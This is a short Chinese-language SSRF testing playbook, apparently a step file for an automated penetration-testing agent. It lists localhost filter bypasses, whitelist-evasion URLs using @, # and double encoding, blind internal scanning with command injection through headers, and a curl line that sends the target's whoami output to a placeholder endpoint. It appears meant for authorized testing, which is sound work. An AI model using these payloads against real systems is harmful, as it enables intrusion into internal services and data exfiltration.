---
id: ssrf
wstg: [WSTG-INPV-19, WSTG-CONF-07]
asvs: [V12.3.1, V5.3.1]
classes: [ssrf]
oracle: [oracle:ssrf]
when_to_use: 存在 url/host/webhook/callback/image 参数，或 Referer 被服务端抓取
inputs: [param, target_host]
kill_budget: 30 请求
---

# SSRF（含白名单与盲打）

## 步骤

1. **确认抓取**：`url=http://<collab>/` 观察 DNS/HTTP 命中；无外带则用内网地址 + 时延差。
2. **黑名单**：`127.1`、`[::1]`、`0x7f000001`、`2130706433`、`localhost.`、`①②⑦.0.0.1`。
3. **白名单**：
   - `http://whitelisted@127.0.0.1/`
   - `http://127.0.0.1#@whitelisted/`
   - `http://127.0.0.1:80%2523@whitelisted/admin`（双重编码让解码次数错位）
   - `http://whitelisted.com.` / `http://WHITELISTED.COM` / `http://whitelisted.com\@127.0.0.1/`
4. **盲打**：扫内网段；用可控头（UA/Referer）投命令或让内网机回调。
5. **外带被墙**：改让目标 `curl -d "answer=$(whoami)" https://<业务域名>/<可写接口>`。

## 判据

- 成立：返回内网内容 / 外带命中 / 内网侧产生可观察副作用。
- 不成立：仅"连接被拒"且无任何副作用。

## 证据

请求原文、命中记录（DNS/HTTP）、或内网回连产生的业务侧痕迹。

## 误报陷阱

- 目标只解析域名不发起请求（DNS only）。
- 网关统一 502 掩盖真实差异。

## 编码纪律

工具会自动给 `%` 再压一层；`%2523` 必须用裸 body 发送，否则变三层。
